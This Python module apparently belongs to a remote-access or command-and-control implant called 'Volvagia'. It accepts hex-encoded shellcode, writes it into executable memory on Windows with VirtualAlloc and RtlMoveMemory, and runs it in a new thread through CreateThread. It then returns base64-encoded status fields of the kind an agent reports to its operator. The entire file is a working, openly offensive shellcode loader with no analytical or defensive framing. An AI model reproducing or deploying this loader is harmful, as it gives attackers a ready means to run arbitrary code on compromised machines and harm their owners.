from __future__ import annotations

import ctypes
import re
import sys
import threading
from typing import Any

SHELLCODE_EXECUTOR_SUFFIX = "amd64" if sys.maxsize > 2**32 else "386"
SHELLCODE_EXECUTOR = f"shellcode_{SHELLCODE_EXECUTOR_SUFFIX}"


def shellcode_available() -> bool:
    return sys.platform == "win32"


def parse_shellcode_hex(command: str) -> bytes:
    cleaned = re.sub(r"\s+", "", command)
    cleaned = cleaned.replace("0x", "").replace("\\x", "").replace(",", "")
    if len(cleaned) % 2:
        raise ValueError("odd-length hex shellcode string")
    return bytes.fromhex(cleaned)


def run_shellcode(command: str) -> dict[str, Any]:
    import base64

    if not shellcode_available():
        msg = "shellcode executor is only implemented on Windows in Volvagia"
        return {
            "output": base64.b64encode(b"").decode("ascii"),
            "stderr": base64.b64encode(msg.encode()).decode("ascii"),
            "exit_code": "-1",
            "status": 1,
            "pid": "1",
        }

    try:
        sc = parse_shellcode_hex(command)
    except ValueError as exc:
        return {
            "output": base64.b64encode(b"").decode("ascii"),
            "stderr": base64.b64encode(str(exc).encode()).decode("ascii"),
            "exit_code": "-1",
            "status": 1,
            "pid": "1",
        }

    ok = _run_windows_shellcode(sc)
    if ok:
        return {
            "output": base64.b64encode(b"Shellcode executed successfully.").decode("ascii"),
            "stderr": base64.b64encode(b"").decode("ascii"),
            "exit_code": "0",
            "status": 0,
            "pid": "0",
        }
    return {
        "output": base64.b64encode(b"").decode("ascii"),
        "stderr": base64.b64encode(b"Shellcode execution failed.").decode("ascii"),
        "exit_code": "-1",
        "status": 1,
        "pid": "1",
    }


def _run_windows_shellcode(shellcode: bytes) -> bool:
    kernel32 = ctypes.windll.kernel32
    ntdll = ctypes.windll.ntdll

    MEM_COMMIT = 0x1000
    MEM_RESERVE = 0x2000
    MEM_RELEASE = 0x8000
    PAGE_EXECUTE_READWRITE = 0x40
    INFINITE = 0xFFFFFFFF

    size = len(shellcode)
    addr = kernel32.VirtualAlloc(0, size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE)
    if not addr:
        return False

    buf = (ctypes.c_char * size).from_buffer_copy(shellcode)
    ntdll.RtlMoveMemory(ctypes.c_void_p(addr), buf, size)

    thread_id = ctypes.c_ulong(0)
    h_thread = kernel32.CreateThread(
        None,
        0,
        ctypes.c_void_p(addr),
        None,
        0,
        ctypes.byref(thread_id),
    )
    if not h_thread:
        kernel32.VirtualFree(ctypes.c_void_p(addr), 0, MEM_RELEASE)
        return False

    def _cleanup() -> None:
        kernel32.WaitForSingleObject(h_thread, INFINITE)
        kernel32.CloseHandle(h_thread)
        kernel32.VirtualFree(ctypes.c_void_p(addr), 0, MEM_RELEASE)

    threading.Thread(target=_cleanup, daemon=True).start()
    return True